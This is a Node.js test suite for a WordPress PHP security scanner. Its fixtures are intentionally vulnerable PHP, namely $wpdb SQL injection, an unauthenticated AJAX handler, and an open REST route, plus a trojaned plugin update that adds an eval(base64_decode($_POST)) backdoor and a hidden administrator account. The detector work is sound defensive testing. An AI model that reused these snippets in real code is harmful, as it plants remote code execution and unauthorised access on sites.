'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');

const { tokenizePhp } = require('../src/core/ast-php-lexer');
const { analyzePhpWordPress, auditPhpPluginUpdateDiff } = require('../src/core/ast-php');

describe('PHP AST/CFG WordPress Security Prover (Wave 2.3)', () => {
  it('catches multi-line and interpolated $wpdb SQL injection from $_GET/$_POST', () => {
    const vulnPhp = `<?php
function fetch_customer() {
  global $wpdb;
  $user_id = $_GET['id'];
  $sql = "SELECT * FROM {$wpdb->prefix}orders WHERE user_id = $user_id";
  $rows = $wpdb->get_results($sql);
  $wpdb->query("DELETE FROM wp_logs WHERE tag = '" . $_POST['tag'] . "'");
  return $rows;
}
`;
    const res = analyzePhpWordPress(vulnPhp, 'orders.php');
    assert.strictEqual(res.ok, false);
    const sqli = res.findings.filter((f) => f.rule === 'wp-php:wpdb-sqli');
    assert.strictEqual(sqli.length, 2, `expected 2 SQLi hits, got ${JSON.stringify(res.findings)}`);
  });

  it('control: stays quiet on $wpdb->prepare(), absint()/intval(), and comments', () => {
    const safePhp = `<?php
// $wpdb->query("SELECT * FROM wp_users WHERE id = " . $_GET['id']);
function fetch_customer_safe() {
  global $wpdb;
  $id = absint($_GET['id']);
  $safe_sql = $wpdb->prepare("SELECT * FROM wp_orders WHERE user_id = %d AND tag = %s", $id, $_POST['tag']);
  $wpdb->get_results($safe_sql);
  $wpdb->query("SELECT * FROM wp_orders WHERE id = " . intval($_REQUEST['order']));
}
`;
    const res = analyzePhpWordPress(safePhp, 'orders-safe.php');
    assert.strictEqual(res.ok, true, `unexpected findings: ${JSON.stringify(res.findings)}`);
    assert.deepStrictEqual(res.findings, []);
  });

  it('catches unauthenticated wp_ajax_nopriv_* state mutations without nonce or capability checks', () => {
    const vulnAjax = `<?php
add_action('wp_ajax_nopriv_reset_site_settings', 'gt_reset_settings');
function gt_reset_settings() {
  update_option('site_mode', $_POST['mode']);
}
`;
    const safeAjax = `<?php
add_action('wp_ajax_nopriv_submit_lead', 'gt_submit_lead');
function gt_submit_lead() {
  check_ajax_referer('gt_lead_nonce', 'nonce');
  update_option('last_lead_at', time());
}
`;
    const vulnRes = analyzePhpWordPress(vulnAjax, 'ajax-vuln.php');
    assert.strictEqual(vulnRes.ok, false);
    assert.ok(vulnRes.findings.some((f) => f.rule === 'wp-php:unauth-ajax-mutation'));

    const safeRes = analyzePhpWordPress(safeAjax, 'ajax-safe.php');
    assert.strictEqual(safeRes.ok, true, `unexpected findings: ${JSON.stringify(safeRes.findings)}`);
  });

  it('catches register_rest_route() with __return_true on POST/DELETE but allows read-only GET', () => {
    const vulnRest = `<?php
register_rest_route('acme/v1', '/settings', array(
  'methods' => 'POST',
  'callback' => 'acme_save_settings',
  'permission_callback' => '__return_true',
));
`;
    const safeRest = `<?php
register_rest_route('acme/v1', '/public-catalog', array(
  'methods' => 'GET',
  'callback' => 'acme_get_catalog',
  'permission_callback' => '__return_true',
));
`;
    const vulnRes = analyzePhpWordPress(vulnRest, 'rest-vuln.php');
    assert.strictEqual(vulnRes.ok, false);
    assert.ok(vulnRes.findings.some((f) => f.rule === 'wp-php:rest-open-permission-callback'));

    const safeRes = analyzePhpWordPress(safeRest, 'rest-safe.php');
    assert.strictEqual(safeRes.ok, true, `unexpected findings: ${JSON.stringify(safeRes.findings)}`);
  });

  it('detects supply-chain backdoors newly introduced in plugin updates', () => {
    const v1 = `<?php
function acme_plugin_init() {
  add_filter('the_content', 'acme_format');
}
`;
    const v2Trojan = `<?php
function acme_plugin_init() {
  add_filter('the_content', 'acme_format');
  if (isset($_POST['x'])) { eval(base64_decode($_POST['x'])); }
  $u = wp_create_user('svc_sync', 'p', 's@example.test');
  $user = new WP_User($u);
  $user->set_role('administrator');
}
`;
    const diffRes = auditPhpPluginUpdateDiff(v1, v2Trojan, 'acme-plugin.php');
    assert.strictEqual(diffRes.ok, false);
    assert.ok(diffRes.findings.some((f) => f.kind === 'eval-dynamic-payload'));
    assert.ok(diffRes.findings.some((f) => f.kind === 'hidden-admin-user-creation'));

    const cleanDiff = auditPhpPluginUpdateDiff(v1, v1 + '\n// harmless comment\n', 'acme-plugin.php');
    assert.strictEqual(cleanDiff.ok, true);
  });

  it('tokenizes large PHP files in strictly linear time', () => {
    const big = '<?php\n' + '  $x = "hello world";\n'.repeat(3000) + '?>';
    const start = Date.now();
    const tokens = tokenizePhp(big);
    const elapsedMs = Date.now() - start;
    assert.ok(tokens.length > 10000);
    assert.ok(elapsedMs < 500, `expected linear tokenization under 500ms, took ${elapsedMs}ms`);
  });
});
